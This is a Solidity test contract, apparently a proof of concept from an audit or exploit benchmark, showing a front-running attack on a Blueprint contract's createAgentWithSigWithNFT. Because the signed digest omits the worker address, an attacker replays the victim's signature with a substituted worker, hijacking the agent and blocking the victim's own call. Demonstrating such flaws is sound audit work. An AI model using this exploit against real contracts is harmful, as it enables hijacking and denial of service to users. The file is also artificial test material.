// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();

        address victim = vm.addr(0xA11CE);
        address attacker = makeAddr("attacker");
        address attackerWorker = makeAddr("attackerWorker");

        // victim owns NFT tokenId 1
        nft.mint(victim, 1);

        // victim signs intent for createAgentWithSigWithNFT (digest covers only
        // projectId, base64RecParam, serverURL - NOT privateWorkerAddress/tokenId)
        string memory proposal = "proposal";
        string memory serverURL = "https://app.crestal.network";
        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // attacker observing the mempool front-runs with substituted privateWorkerAddress
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithSigWithNFT(
            pid, proposal, attackerWorker, serverURL, sig, 1
        );

        // harmful outcome: victim's agent is bound to attacker-chosen worker
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(requestID);
        assertTrue(w == attackerWorker, "worker not hijacked");
        assertTrue(st == BlueprintCore.Status.Pickup, "not picked");

        // victim's own intended transaction now reverts (projectId exists)
        vm.prank(victim);
        try blueprint.createAgentWithSigWithNFT(pid, proposal, victim, serverURL, sig, 1) {
            fail("victim call should revert");
        } catch {
            // expected: DoS
        }
    }
}
